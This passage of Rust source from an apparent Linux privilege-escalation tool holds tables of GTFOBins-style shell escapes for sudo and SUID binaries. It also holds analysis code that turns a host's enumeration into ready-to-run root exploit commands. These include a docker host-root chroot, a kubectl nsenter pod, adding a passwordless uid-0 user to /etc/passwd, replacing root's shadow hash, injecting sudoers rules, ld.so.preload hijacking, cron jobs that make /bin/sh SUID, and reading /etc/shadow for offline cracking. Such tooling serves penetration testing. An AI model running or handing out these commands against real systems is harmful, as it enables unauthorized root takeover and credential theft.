    kb("docker", "docker", "run -v /:/mnt --rm -it alpine chroot /mnt sh", "the Docker daemon is root: mount the host root filesystem into a container and chroot"),
    kb("kubectl", "kubectl", r#"run pwn --rm -it --image=alpine --restart=Never --overrides='{"spec":{"hostPID":true,"containers":[{"name":"pwn","image":"alpine","command":["nsenter","-t","1","-m","-u","-i","-n","-p","sh"],"stdin":true,"tty":true}]}}'"#, "kubectl runs with sudo's credentials: start a pod that nsenters PID 1 on the host (or mount the host root via hostPath)"),
    kb("systemctl", "systemctl", "status", "systemctl pages its output through less as root: type !/bin/sh at the pager prompt"),
    kb("apt", "apt", "update -o APT::Update::Pre-Invoke::=/bin/sh", "APT's Pre-Invoke hook runs a shell as root"),
    kb("apt-get", "apt-get", "update -o APT::Update::Pre-Invoke::=/bin/sh", "APT's Pre-Invoke hook runs a shell as root"),
    kb("git", "git", "-p help", "git pages its help as root: type !/bin/sh at the pager prompt"),
    kb("ssh", "ssh", "-o ProxyCommand=';sh 0<&2 1>&2' x", "ssh runs ProxyCommand through a shell as root"),
    kb("man", "man", "man", "man's pager runs as root: type !/bin/sh"),
    kb("sed", "sed", "-n '1e exec sh 1>&0' /etc/hosts", "GNU sed's e command executes a shell as root"),
    kb("ed", "ed", "", "inside ed type !/bin/sh"),
    kb("journalctl", "journalctl", "", "journalctl pages its output as root: type !/bin/sh"),
    kb("rsync", "rsync", r#"-e 'sh -c "sh 0<&2 1>&2"' 127.0.0.1:/dev/null"#, "rsync's -e transport command runs through a shell as root"),
    kb("busybox", "busybox", "sh", "busybox sh starts a root shell"),
    kb(
        "fail2ban-client",
        "fail2ban-client",
        "-c /tmp/.conch-f2b -v restart",
        "write an attacker-owned config dir (fail2ban.conf, jail.local with an enabled jail, action.d/x.conf whose actionstart runs /bin/sh) and run fail2ban-client -c DIR -v restart: the root fail2ban server executes actionstart as root (e.g. copy /bin/bash to /tmp, chmod 4755 it, then run it with -p)",
    ),
];

/// SUID escalations: `<suid-path> <args>` keeps euid 0 and spawns a shell.
const SUID_KB: &[KbEntry] = &[
    kb(
        "find",
        "find",
        r#". -exec /bin/sh -p \; -quit"#,
        "find -exec runs /bin/sh -p with euid 0",
    ),
    kb("bash", "bash", "-p", "bash -p keeps the SUID effective uid"),
    kb(
        "sh",
        "sh",
        "-p",
        "sh -p keeps the SUID effective uid (bash -p is more reliable across distros)",
    ),
    kb("dash", "dash", "-p", "dash -p keeps the SUID effective uid"),
    kb("ash", "ash", "-p", "ash -p keeps the SUID effective uid"),
    kb("ksh", "ksh", "-p", "ksh -p keeps the SUID effective uid"),
    kb(
        "vim",
        "vim",
        "-c ':!/bin/sh'",
        "vim's :! shell inherits euid 0",
    ),
    kb(
        "vi",
        "vi",
        "-c ':!/bin/sh'",
        "vi's :! shell inherits euid 0",
    ),
    kb(
        "nano",
        "nano",
        "",
        "inside nano press Ctrl-R then Ctrl-X and run: reset; sh 1>&0 2>&0",
    ),
    kb(
        "pico",
        "nano",
        "",
        "pico is nano: Ctrl-R then Ctrl-X, then reset; sh 1>&0 2>&0",
    ),
    kb(
        "less",
        "less",
        "/etc/passwd",
        "type !/bin/sh in the pager; less may drop privileges without -p",
    ),
    kb("more", "more", "/etc/passwd", "type !/bin/sh in the pager"),
    kb(
        "awk",
        "awk",
        r#"'BEGIN {system("/bin/sh")}'"#,
        "awk's system() runs a shell with euid 0",
    ),
    kb(
        "gawk",
        "gawk",
        r#"'BEGIN {system("/bin/sh")}'"#,
        "gawk's system() runs a shell with euid 0",
    ),
    kb(
        "mawk",
        "mawk",
        r#"'BEGIN {system("/bin/sh")}'"#,
        "mawk's system() runs a shell with euid 0",
    ),
    kb(
        "nawk",
        "nawk",
        r#"'BEGIN {system("/bin/sh")}'"#,
        "nawk's system() runs a shell with euid 0",
    ),
    kb(
        "python",
        "python",
        r#"-c 'import os; os.execl("/bin/sh", "sh", "-p")'"#,
        "python execs /bin/sh -p with euid 0",
    ),
    kb(
        "python2",
        "python",
        r#"-c 'import os; os.execl("/bin/sh", "sh", "-p")'"#,
        "python2 execs /bin/sh -p with euid 0",
    ),
    kb(
        "python3",
        "python",
        r#"-c 'import os; os.execl("/bin/sh", "sh", "-p")'"#,
        "python3 execs /bin/sh -p with euid 0",
    ),
    kb(
        "perl",
        "perl",
        r#"-e 'exec "/bin/sh";'"#,
        "perl execs a shell with euid 0",
    ),
    kb(
        "ruby",
        "ruby",
        r#"-e 'exec "/bin/sh"'"#,
        "ruby execs a shell with euid 0",
    ),
    kb(
        "php",
        "php",
        r#"-r 'system("/bin/sh");'"#,
        "php runs a shell with euid 0",
    ),
    kb(
        "node",
        "node",
        r#"-e 'require("child_process").spawn("/bin/sh", {stdio: [0, 1, 2]})'"#,
        "node spawns a shell with euid 0",
    ),
    kb(
        "lua",
        "lua",
        r#"-e 'os.execute("/bin/sh")'"#,
        "lua runs a shell with euid 0",
    ),
    kb(
        "env",
        "env",
        "/bin/sh -p",
        "env executes /bin/sh -p with euid 0",
    ),
    kb(
        "tar",
        "tar",
        "-cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh",
        "tar's checkpoint-action runs a shell with euid 0",
    ),
    kb(
        "zip",
        "zip",
        r#"/tmp/x.zip /etc/hosts -T -TT '/bin/sh #'"#,
        "zip's -TT test hook runs a shell with euid 0",
    ),
    kb("busybox", "busybox", "sh", "busybox sh runs with euid 0"),
    kb(
        "nmap",
        "nmap",
        "--interactive",
        "older nmap: run !sh at the interactive prompt",
    ),
];

/// SUID binaries that are normal system files and have no built-in escape (noted, not ranked).
const SUID_BENIGN: &[&str] = &[
    "su",
    "sudo",
    "passwd",
    "chsh",
    "chfn",
    "newgrp",
    "gpasswd",
    "expiry",
    "chage",
    "at",
    "crontab",
    "mount",
    "umount",
    "mount.cifs",
    "mount.nfs",
    "fusermount",
    "fusermount3",
    "ping",
    "ping6",
    "ssh-agent",
    "ssh-keysign",
    "wall",
    "write",
    "sg",
    "pkexec",
    "polkit-agent-helper-1",
    "dbus-daemon-launch-helper",
    "chrome-sandbox",
    "ntfs-3g",
    "snap-confine",
    "unix_chkpwd",
    "pam_extrausers_chkpwd",
    "Xorg",
    "traceroute",
    "traceroute6",
    "vlock",
    "lppasswd",
    "pppd",
    "suexec",
    "procmail",
    "start-stop-daemon",
];

fn gtfobins(page: &str, section: &str) -> String {
    format!("https://gtfobins.github.io/gtfobins/{page}/#{section}")
}

/// Look up a binary name in a knowledge base, tolerating version suffixes (`python3.8`,
/// `vim.basic`, `perl5.30`, `python3.11`).
fn lookup<'a>(kb: &'a [KbEntry], bin: &str) -> Option<&'a KbEntry> {
    let lower = bin.to_ascii_lowercase();
    let mut cands: Vec<String> = vec![lower.clone()];
    if let Some(dot) = lower.find('.') {
        cands.push(lower[..dot].to_string());
    }
    cands.push(
        lower
            .trim_end_matches(|c: char| c.is_ascii_digit() || c == '.')
            .to_string(),
    );
    for p in [
        "python3", "python2", "python", "perl", "ruby", "php", "node", "lua", "busybox",
    ] {
        if lower.starts_with(p) {
            cands.push(p.to_string());
        }
    }
    for c in cands {
        if c.is_empty() {
            continue;
        }
        if let Some(e) = kb.iter().find(|e| e.bin == c) {
            return Some(e);
        }
    }
    None
}

fn basename(path: &str) -> &str {
    path.rsplit('/').next().unwrap_or(path)
}

// ---------------------------------------------------------------------------------------------
// Sudo rule parsing
// ---------------------------------------------------------------------------------------------

/// One command item from a `sudo -l` rule after expanding tags and comma-separated commands.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SudoRule {
    /// Run-as specification from the leading parentheses (`ALL`, `ALL : ALL`, `root`, ...).
    pub runas: String,
    /// True when `NOPASSWD:` applies to this item.
    pub nopasswd: bool,
    /// Command specification as written (`ALL`, `/usr/bin/vim`, `/usr/bin/find /tmp`, ...).
    pub command: String,
}

/// Strip leading sudo tags (`NOPASSWD:`, `SETENV:`, ...) from a command item. Returns whether
/// `NOPASSWD` was among them and the remaining command text.
fn strip_sudo_tags(mut s: &str) -> (bool, &str) {
    let mut nopasswd = false;
    const TAGS: &[&str] = &[
        "NOPASSWD",
        "PASSWD",
        "NOEXEC",
        "EXEC",
        "SETENV",
        "NOSETENV",
        "LOG_INPUT",
        "NOLOG_INPUT",
        "LOG_OUTPUT",
        "NOLOG_OUTPUT",
        "MAIL",
        "NOMAIL",
        "FOLLOW",
        "NOFOLLOW",
        "INTERCEPT",
        "NOINTERCEPT",
    ];
    loop {
        let trimmed = s.trim_start();
        let upper = trimmed.to_ascii_uppercase();
        let mut stripped = false;
        for tag in TAGS {
            if upper.starts_with(tag) {
                let rest = &trimmed[tag.len()..];
                if let Some(after) = rest.trim_start().strip_prefix(':') {
                    if *tag == "NOPASSWD" {
                        nopasswd = true;
                    }
                    s = after.trim_start();
                    stripped = true;
                    break;
                }
            }
        }
        if !stripped {
            break;
        }
    }
    (nopasswd, s.trim())
}

/// Expand `sudo -l` rule lines into individual command items.
pub fn expand_sudo_rules(rules: &[String]) -> Vec<SudoRule> {
    let mut out: Vec<SudoRule> = Vec::new();
    for rule in rules {
        let mut s = rule.trim();
        let mut runas = String::new();
        let mut base_nopasswd = false;
        if let Some(rest) = s.strip_prefix('(') {
            if let Some(end) = rest.find(')') {
                runas = collapse_ws(&rest[..end]);
                s = rest[end + 1..].trim();
            }
        }
        // Leading tags that apply to the whole rule.
        let (np, rest) = strip_sudo_tags(s);
        base_nopasswd |= np;
        s = rest;
        if s.is_empty() {
            continue;
        }
        for part in s.split(',') {
            let (np_item, cmd) = strip_sudo_tags(part.trim());
            let cmd = collapse_ws(cmd);
            if cmd.is_empty() {
                continue;
            }
            out.push(SudoRule {
                runas: runas.clone(),
                nopasswd: base_nopasswd || np_item,
                command: cmd,
            });
        }
    }
    out
}

// ---------------------------------------------------------------------------------------------
// Version parsing helpers
// ---------------------------------------------------------------------------------------------

/// Parse a kernel release (`5.15.0-91-generic`, `4.4.0-116-generic`) into `(major, minor, patch)`.
pub fn parse_kernel_version(kernel: &str) -> Option<(u32, u32, u32)> {
    let core = kernel.trim().split('-').next().unwrap_or("");
    let mut it = core.split('.');
    let major = it.next()?.parse::<u32>().ok()?;
    let minor = it.next().unwrap_or("0").parse::<u32>().unwrap_or(0);
    let patch = it.next().unwrap_or("0").parse::<u32>().unwrap_or(0);
    Some((major, minor, patch))
}

/// Parse a sudo version string (`1.9.5p2`, `1.8.31`) into `(major, minor, patch, plvl)`.
pub fn parse_sudo_version(v: &str) -> Option<(u32, u32, u32, u32)> {
    let v = v.trim();
    if v.is_empty() {
        return None;
    }
    let (core, plvl) = match v.split_once('p') {
        Some((c, p)) => (c, p.parse::<u32>().unwrap_or(0)),
        None => (v, 0),
    };
    let mut it = core.split('.');
    let major = it.next()?.parse::<u32>().ok()?;
    let minor = it.next()?.parse::<u32>().ok()?;
    let patch = it.next().unwrap_or("0").parse::<u32>().unwrap_or(0);
    Some((major, minor, patch, plvl))
}

/// True when a sudo version is in the Baron Samedit (CVE-2021-3156) range:
/// 1.8.2 – 1.8.31p2 and 1.9.0 – 1.9.5p1 (plus the legacy 1.7.10p7 – 1.7.10p9).
pub fn baron_samedit_range(v: (u32, u32, u32, u32)) -> bool {
    let (ma, mi, pa, pl) = v;
    match (ma, mi) {
        (1, 8) => pa >= 2 && (pa < 31 || (pa == 31 && pl <= 2)),
        (1, 9) => pa < 5 || (pa == 5 && pl <= 1),
        (1, 7) => pa == 10 && (7..=9).contains(&pl),
        _ => false,
    }
}

/// Extract a polkit/pkexec version (`pkexec version 0.105`) from check output.
pub fn parse_polkit_version(output: &str) -> Option<(u32, u32, u32)> {
    for raw in output.lines() {
        let line = raw.trim();
        let lower = line.to_ascii_lowercase();
        let idx = match lower.find("version") {
            Some(i) => i + "version".len(),
            None => continue,
        };
        let rest = line[idx..].trim_start_matches(|c: char| c == ':' || c.is_whitespace());
        let token: String = rest
            .chars()
            .take_while(|c| c.is_ascii_digit() || *c == '.')
            .collect();
        if token.is_empty() {
            continue;
        }
        let mut it = token.split('.');
        let a = it.next().and_then(|x| x.parse::<u32>().ok());
        let b = it.next().and_then(|x| x.parse::<u32>().ok()).unwrap_or(0);
        let c = it.next().and_then(|x| x.parse::<u32>().ok()).unwrap_or(0);
        if let Some(a) = a {
            return Some((a, b, c));
        }
    }
    None
}

// ---------------------------------------------------------------------------------------------
// Analysis
// ---------------------------------------------------------------------------------------------

const HACKTRICKS: &str = "https://book.hacktricks.xyz/linux-hardening/privilege-escalation";

fn conf_order(c: &str) -> u8 {
    match c {
        "high" => 0,
        "medium" => 1,
        _ => 2,
    }
}

struct Builder {
    candidates: Vec<Candidate>,
    hints: Vec<KernelHint>,
    notes: Vec<String>,
    next_rank: u32,
    seen: Vec<String>,
}

impl Builder {
    fn new() -> Self {
        Self {
            candidates: Vec::new(),
            hints: Vec::new(),
            notes: Vec::new(),
            next_rank: 0,
            seen: Vec::new(),
        }
    }

    #[allow(clippy::too_many_arguments)]
    fn cand(
        &mut self,
        vector: &str,
        title: impl Into<String>,
        evidence: impl Into<String>,
        command: impl Into<String>,
        why: impl Into<String>,
        confidence: &str,
        reference: impl Into<String>,
    ) {
        let title = title.into();
        let key = format!("{vector}|{title}");
        if self.seen.contains(&key) {
            return;
        }
        self.seen.push(key);
        self.next_rank += 1;
        self.candidates.push(Candidate {
            rank: self.next_rank,
            vector: vector.to_string(),
            title,
            evidence: evidence.into(),
            command: command.into(),
            why: why.into(),
            confidence: confidence.to_string(),
            reference: reference.into(),
        });
    }

    fn note(&mut self, s: impl Into<String>) {
        let s = s.into();
        if !s.is_empty() && !self.notes.contains(&s) {
            self.notes.push(s);
        }
    }
}

/// Analyse an [`EnumReport`] and return ranked escalation candidates, kernel hints and notes.
/// Pure function: no I/O, deterministic for a given report.
pub fn analyze(report: &EnumReport) -> Analysis {
    let mut b = Builder::new();
    let s = &report.summary;

    // 1. Already root.
    if s.uid == "0" {
        b.cand(
            "identity",
            "Shell is already root",
            format!(
                "uid=0 ({})",
                if s.user.is_empty() { "root" } else { &s.user }
            ),
            "id",
            "The session already runs as uid 0 — no escalation is needed.",
            "high",
            "",
        );
    }

    analyze_sudo(s, &mut b);
    analyze_suid(s, &mut b);
    analyze_caps(s, &mut b);
    analyze_groups(s, &mut b);
    analyze_writable(report, &mut b);
    analyze_pkexec(report, &mut b);
    analyze_kernel(s, &mut b);
    analyze_cron(s, &mut b);
    analyze_path(report, &mut b);
    analyze_credentials(s, &mut b);

    if b.candidates.is_empty() {
        b.note("No escalation candidate matched the built-in knowledge base — review the raw check output manually.");
    }
    let mut candidates = std::mem::take(&mut b.candidates);
    candidates.sort_by(|x, y| {
        conf_order(&x.confidence)
            .cmp(&conf_order(&y.confidence))
            .then(x.rank.cmp(&y.rank))
    });
    Analysis {
        session: report.session.clone(),
        generated_at: now_unix(),
        candidates,
        kernel_hints: b.hints,
        notes: b.notes,
    }
}

fn rule_evidence(runas: &str, nopasswd: bool, command: &str) -> String {
    format!(
        "({}) {}{}",
        if runas.is_empty() { "?" } else { runas },
        if nopasswd { "NOPASSWD: " } else { "" },
        command
    )
}

fn analyze_sudo(s: &Summary, b: &mut Builder) {
    for rule in expand_sudo_rules(&s.sudo_rules) {
        let evidence = rule_evidence(&rule.runas, rule.nopasswd, &rule.command);
        if rule.command.eq_ignore_ascii_case("ALL") {
            let conf = if rule.nopasswd { "high" } else { "medium" };
            let title = if rule.nopasswd {
                "sudo: ALL commands allowed (NOPASSWD)"
            } else {
                "sudo: ALL commands allowed (password required)"
            };
            b.cand(
                "sudo",
                title,
                evidence,
                "sudo su -",
                "The rule lets the user run any command as root: `sudo su -` (or `sudo -i`) opens a root shell.",
                conf,
                "https://gtfobins.github.io/gtfobins/sudo/",
            );
            continue;
        }
        let mut toks = rule.command.split_whitespace();
        let path = match toks.next() {
            Some(p) => p,
            None => continue,
        };
        let args: Vec<&str> = toks.collect();
        let arg_str = args.join(" ");
        let pinned = !args.is_empty();
        let bin = basename(path);
        match lookup(SUDO_KB, bin) {
            Some(e) => {
                let command = if !e.stdin.is_empty() {
                    let tail = if pinned { arg_str.as_str() } else { e.args };
                    format!("{} | sudo {path} {tail}", e.stdin)
                } else if pinned {
                    format!("sudo {path} {arg_str}")
                } else if e.args.is_empty() {
                    format!("sudo {path}")
                } else {
                    format!("sudo {path} {}", e.args)
                };
                let mut why = e.why.to_string();
                let conf = if pinned && !e.args.is_empty() && e.args != arg_str {
                    why.push_str(&format!(
                        " Note: the rule pins the arguments ({arg_str}); adapt the GTFOBins technique to that invocation."
                    ));
                    "medium"
                } else if rule.nopasswd {
                    "high"
                } else {
                    why.push_str(
                        " The rule is not NOPASSWD, so sudo may ask for the user's password.",
                    );
                    "medium"
                };
                let title = if rule.nopasswd {
                    format!("sudo {bin} (NOPASSWD)")
                } else {
                    format!("sudo {bin}")
                };
                b.cand(
                    "sudo",
                    title,
                    evidence,
                    command,
                    why,
                    conf,
                    gtfobins(e.page, "sudo"),
                );
            }
            None => {
                let command = if pinned {
                    format!("sudo {path} {arg_str}")
                } else {
                    format!("sudo {path}")
                };
                b.cand(
                    "sudo",
                    format!("sudo {bin} (not in built-in table)"),
                    evidence,
                    command,
                    format!("{bin} is not in conch's built-in GTFOBins table — check its GTFOBins page for a shell escape with these arguments."),
                    "low",
                    format!("https://gtfobins.github.io/gtfobins/{bin}/"),
                );
            }
        }
    }
}

fn analyze_suid(s: &Summary, b: &mut Builder) {
    let mut other: Vec<String> = Vec::new();
    for path in &s.suid_bins {
        let bin = basename(path);
        if bin == "pkexec" {
            continue; // handled by the pkexec vector
        }
        if let Some(e) = lookup(SUID_KB, bin) {
            let command = if e.args.is_empty() {
                path.clone()
            } else {
                format!("{path} {}", e.args)
            };
            b.cand(
                "suid",
                format!("SUID {bin}"),
                format!("SUID binary: {path}"),
                command,
                e.why,
                "high",
                gtfobins(e.page, "suid"),
            );
        } else if !SUID_BENIGN.contains(&bin) && !other.iter().any(|x| x == bin) {
            other.push(bin.to_string());
        }
    }
    if !other.is_empty() {
        other.truncate(20);
        b.note(format!(
            "SUID binaries without a built-in escape (review manually against GTFOBins): {}",
            other.join(", ")
        ));
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Interp {
    Python,
    Perl,
    Ruby,
    Php,
    Node,
    Bash,
    Other,
}

fn interpreter_kind(bin: &str) -> Interp {
    let l = bin.to_ascii_lowercase();
    if l.starts_with("python") {
        Interp::Python
    } else if l.starts_with("perl") {
        Interp::Perl
    } else if l.starts_with("ruby") {
        Interp::Ruby
    } else if l.starts_with("php") {
        Interp::Php
    } else if l.starts_with("node") {
        Interp::Node
    } else if l == "bash" {
        Interp::Bash
    } else {
        Interp::Other
    }
}

fn interp_page(k: Interp) -> &'static str {
    match k {
        Interp::Python => "python",
        Interp::Perl => "perl",
        Interp::Ruby => "ruby",
        Interp::Php => "php",
        Interp::Node => "node",
        Interp::Bash => "bash",
        Interp::Other => "",
    }
}

fn analyze_caps(s: &Summary, b: &mut Builder) {
    const READERS: &[&str] = &[
        "cat", "less", "more", "head", "tail", "tar", "cp", "grep", "egrep", "fgrep", "awk",
        "gawk", "mawk", "sed", "vim", "vi", "nano", "base64", "xxd", "strings", "dd", "sort",
        "cut", "tr", "od", "zip",
    ];
    for line in &s.cap_bins {
        let (path, caps_raw) = match line.split_once(" cap_") {
            Some((p, c)) => (p.trim(), format!("cap_{c}")),
            None => continue,
        };
        let (caps_part, flags) = match caps_raw.split_once('=') {
            Some((c, f)) => (c.to_string(), f.trim().to_string()),
            None => (caps_raw.clone(), String::new()),
        };
        let caps: Vec<String> = caps_part
            .split(',')
            .map(|c| c.trim().to_string())
            .filter(|c| !c.is_empty())
            .collect();
        let bin = basename(path);
        let lower = bin.to_ascii_lowercase();
        let kind = interpreter_kind(bin);
        let effective = flags.contains('e');
        let has = |c: &str| caps.iter().any(|x| x == c);

        if has("cap_setuid") && effective {
            let (command, why, conf): (String, String, &str) = match kind {
                Interp::Python => (format!("{path} -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'"), "cap_setuid lets python call setuid(0): the shell it spawns is root.".into(), "high"),
                Interp::Perl => (format!("{path} -e 'use POSIX qw(setuid); POSIX::setuid(0); exec \"/bin/sh\";'"), "cap_setuid lets perl call setuid(0) and exec a root shell.".into(), "high"),
                Interp::Ruby => (format!("{path} -e 'Process::Sys.setuid(0); exec \"/bin/sh\"'"), "cap_setuid lets ruby call setuid(0) and exec a root shell.".into(), "high"),
                Interp::Php => (format!("{path} -r 'posix_setuid(0); system(\"/bin/sh\");'"), "cap_setuid lets PHP call posix_setuid(0) and run a root shell.".into(), "high"),
                Interp::Node => (format!("{path} -e 'process.setuid(0); require(\"child_process\").spawn(\"/bin/sh\", {{stdio: [0, 1, 2]}})'"), "cap_setuid lets node call process.setuid(0) and spawn a root shell.".into(), "high"),
                Interp::Bash => (format!("{path} -p -c 'id'"), "cap_setuid on bash is less direct (bash does not call setuid itself): bash -p keeps the effective capability set — confirm with `bash -p -c id` and prefer an interpreter below when available.".into(), "medium"),
                Interp::Other => (format!("getcap {path}"), format!("{bin} carries cap_setuid+ep but is not in the built-in capability table: it can call setuid(0) — check GTFOBins#capabilities for this binary."), "low"),
            };
            let reference = if kind == Interp::Other {
                "https://gtfobins.github.io/#+capabilities".to_string()
            } else {
                gtfobins(interp_page(kind), "capabilities")
            };
            b.cand(
                "capabilities",
                format!("cap_setuid on {bin}"),
                line.clone(),
                command,
                why,
                conf,
                reference,
            );
            continue;
        }

        if effective && (has("cap_dac_read_search") || has("cap_dac_override")) {
            let cap = if has("cap_dac_read_search") {
                "cap_dac_read_search"
            } else {
                "cap_dac_override"
            };
            let (command, conf): (String, &str) = match kind {
                Interp::Python => (format!("{path} -c 'print(open(\"/etc/shadow\").read())'"), "medium"),
                Interp::Perl => (format!("{path} -e 'open(F,\"/etc/shadow\"); print while <F>'"), "medium"),
                Interp::Ruby => (format!("{path} -e 'puts File.read(\"/etc/shadow\")'"), "medium"),
                Interp::Php => (format!("{path} -r 'echo file_get_contents(\"/etc/shadow\");'"), "medium"),
                Interp::Node => (format!("{path} -e 'console.log(require(\"fs\").readFileSync(\"/etc/shadow\",\"utf8\"))'"), "medium"),
                _ if READERS.contains(&lower.as_str()) => (format!("{path} /etc/shadow"), "medium"),
                _ => (format!("getcap {path}"), "low"),
            };
            let reference = if kind == Interp::Other && !READERS.contains(&lower.as_str()) {
                "https://gtfobins.github.io/#+capabilities".to_string()
            } else if kind == Interp::Other {
                format!("https://gtfobins.github.io/gtfobins/{bin}/#capabilities")
            } else {
                gtfobins(interp_page(kind), "capabilities")
            };
            b.cand(
                "capabilities",
                format!("{cap} on {bin} — read /etc/shadow"),
                line.clone(),
                command,
                format!("{bin} carries {cap}+{flags}: it can read root-only files such as /etc/shadow — crack root's hash offline (hashcat -m 1800 / john) or read other protected files."),
                conf,
                reference,
            );
            continue;
        }

        if effective && has("cap_sys_admin") {
            b.note(format!(
                "cap_sys_admin on {path} is effectively root (mount, module and namespace operations): {line}"
            ));
        } else {
            b.note(format!("file capabilities on {path}: {caps_part}{flags}"));
        }
    }
}

fn analyze_groups(s: &Summary, b: &mut Builder) {
    let g = &s.groups;
    if s.docker_group {
        b.cand(
            "groups",
            "User is in the docker group",
            "groups: docker",
            "docker run -v /:/mnt --rm -it alpine chroot /mnt sh",
            "The Docker daemon runs as root: mounting the host root filesystem into a container and chrooting into it gives a root shell on the host.",
            "high",
            "https://gtfobins.github.io/gtfobins/docker/#shell",
        );
    }
    if s.lxd_group {
        b.cand(
            "groups",
            "User is in the lxd group",
            "groups: lxd",
            "lxc init images:alpine/3.18 c -c security.privileged=true && lxc config device add c root disk path=/ pool=default && lxc start c && lxc exec c -- /bin/sh",
            "Members of lxd can create a privileged container that mounts the host root filesystem at / (inside the container) — root on the host.",
            "high",
            format!("{HACKTRICKS}#lxd-group"),
        );
    }
    if s.disk_group {
        b.cand(
            "groups",
            "User is in the disk group",
            "groups: disk",
            "debugfs -R 'cat /etc/shadow' /dev/sda1 2>/dev/null || cat /dev/sda1 | strings | grep -i root",
            "Members of disk can read raw block devices: read /etc/shadow or edit files offline. Confirm the root device name with `lsblk` / `df` first (sda1, nvme0n1p1, vda1, ...).",
            "medium",
            format!("{HACKTRICKS}#disk-group"),
        );
    }
    if g.iter()
        .any(|x| matches!(x.as_str(), "sudo" | "admin" | "wheel"))
    {
        b.note("User is in the sudo/admin/wheel group — `sudo -l` may need the user's password, but any password found elsewhere grants root.");
    }
    if g.iter().any(|x| x == "adm") {
        b.note("User is in the adm group — log files under /var/log are readable and may contain credentials or cron output.");
    }
}

fn analyze_writable(report: &EnumReport, b: &mut Builder) {
    let s = &report.summary;
    let user = if s.user.is_empty() {
        "pwn".to_string()
    } else {
        s.user.clone()
    };
    let path_dirs: Vec<String> = report
        .checks
        .iter()
        .find(|c| c.id == "environment")
        .map(|c| sections(&c.output))
        .map(|sec| {
            section_lines(&sec, "path_check")
                .into_iter()
                .filter_map(|l| {
                    l.strip_prefix("WRITABLE_PATH ")
                        .map(|d| d.trim().trim_end_matches('/').to_string())
                })
                .collect()
        })
        .unwrap_or_default();
    let mut generic: u32 = 0;
    for raw in &s.writable_files {
        let is_dir = raw.ends_with('/');
        let p = raw.trim_end_matches('/');
        if is_dir && path_dirs.iter().any(|d| d == p) {
            continue; // PATH-hijack candidates are emitted by analyze_path
        }
        let ev = format!("{raw} is writable by {user}");
        let profile_cmd = if is_dir {
            format!("echo 'chmod +s /bin/sh' >> {p}/pwn.sh")
        } else {
            format!("echo 'chmod +s /bin/sh' >> {p}")
        };
        match p {
            "/etc/passwd" => b.cand(
                "writable",
                "/etc/passwd is writable",
                ev,
                "echo 'pwn::0:0:root:/root:/bin/sh' >> /etc/passwd && su pwn",
                "Append a passwordless uid-0 user (password field empty) and switch to it with `su pwn` (openssl passwd -6 can be used to set a hash instead).",
                "high",
                format!("{HACKTRICKS}#writable-etc-passwd"),
            ),
            "/etc/shadow" => b.cand(
                "writable",
                "/etc/shadow is writable",
                ev,
                "echo \"root:$(openssl passwd -6 pwn):19000:0:99999:7:::\" > /etc/shadow && su root",
                "Replace root's password hash with a known one (password: pwn) and `su root`. This example overwrites the whole file — keep the other entries if they matter.",
                "medium",
                format!("{HACKTRICKS}#writable-etc-shadow"),
            ),
            "/etc/sudoers" => b.cand(
                "writable",
                "/etc/sudoers is writable",
                ev,
                format!("echo '{user} ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers && sudo -i"),
                "Append a NOPASSWD rule for the current user and open a root shell with sudo -i.",
                "high",
                format!("{HACKTRICKS}#writable-sudoers"),
            ),
            "/etc/sudoers.d" => b.cand(
                "writable",
                "/etc/sudoers.d is writable",
                ev,
                format!("echo '{user} ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/pwn && chmod 440 /etc/sudoers.d/pwn && sudo -i"),
                "Drop a new sudoers fragment granting the current user passwordless root and open a root shell with sudo -i.",
                "high",
                format!("{HACKTRICKS}#writable-sudoers"),
            ),
            "/etc/group" => b.cand(
                "writable",
                "/etc/group is writable",
                ev,
                format!("echo 'sudo:x:27:{user}' >> /etc/group"),
                "Add the user to the sudo/wheel group (GID 27 is sudo on Debian/Ubuntu) and re-login; group membership changes only apply to new sessions.",
                "low",
                HACKTRICKS,
            ),
            "/etc/ld.so.preload" => b.cand(
                "writable",
                "/etc/ld.so.preload is writable",
                ev,
                "echo '/tmp/evil.so' > /etc/ld.so.preload",
                "Every dynamically linked root process will load /tmp/evil.so: compile a shared object with a constructor that runs `chmod +s /bin/sh` (gcc -shared -fPIC -o /tmp/evil.so evil.c).",
                "medium",
                format!("{HACKTRICKS}#ld_preload"),
            ),
            "/etc/ld.so.conf" | "/etc/ld.so.conf.d" => b.cand(
                "writable",
                "/etc/ld.so.conf is writable",
                ev,
                "echo '/tmp' > /etc/ld.so.conf.d/evil.conf && ldconfig",
                "Add a library search directory, run ldconfig, then place a malicious library named like one a SUID/root binary loads (or pair with /etc/ld.so.preload).",
                "medium",
                format!("{HACKTRICKS}#ld_preload"),
            ),
            "/etc/profile" | "/etc/bash.bashrc" | "/etc/zsh" | "/etc/profile.d" => b.cand(
                "writable",
                format!("{p} is writable"),
                ev,
                profile_cmd,
                "Shell startup files run as root the next time root opens a login/interactive shell (for example `su -` from a root cron job or an admin logging in).",
                "medium",
                format!("{HACKTRICKS}#writable-profile"),
            ),
            "/etc/environment" => b.cand(
                "writable",
                "/etc/environment is writable",
                ev,
                "echo 'BASH_ENV=/tmp/pwn.sh' >> /etc/environment",
                "Environment variables loaded for every PAM session; a less direct path — useful when combined with a root login shell.",
                "low",
                HACKTRICKS,
            ),
            "/etc/crontab" => b.cand(
                "writable",
                "/etc/crontab is writable",
                ev,
                "echo '* * * * * root chmod +s /bin/sh' >> /etc/crontab",
                "Add a job that runs as root every minute; /bin/sh becomes SUID root within a minute — then run `/bin/sh -p`.",
                "high",
                format!("{HACKTRICKS}#cron-jobs"),
            ),
            "/etc/cron.d" => b.cand(
                "writable",
                "/etc/cron.d is writable",
                ev,
                "echo '* * * * * root chmod +s /bin/sh' > /etc/cron.d/pwn",
                "Drop a root cron job that runs every minute; /bin/sh becomes SUID root within a minute — then run `/bin/sh -p`.",
                "high",
                format!("{HACKTRICKS}#cron-jobs"),
            ),
            "/etc/cron.daily" | "/etc/cron.hourly" | "/etc/cron.weekly" | "/etc/cron.monthly" => b.cand(
                "writable",
                format!("{p} is writable"),
                ev,
                format!("printf '#!/bin/sh\\nchmod +s /bin/sh\\n' > {p}/pwn && chmod +x {p}/pwn"),
                "Drop a script into a root-run cron directory; it executes at the next scheduled run (hourly: within the hour, daily: typically overnight) and makes /bin/sh SUID root.",
                "high",
                format!("{HACKTRICKS}#cron-jobs"),
            ),
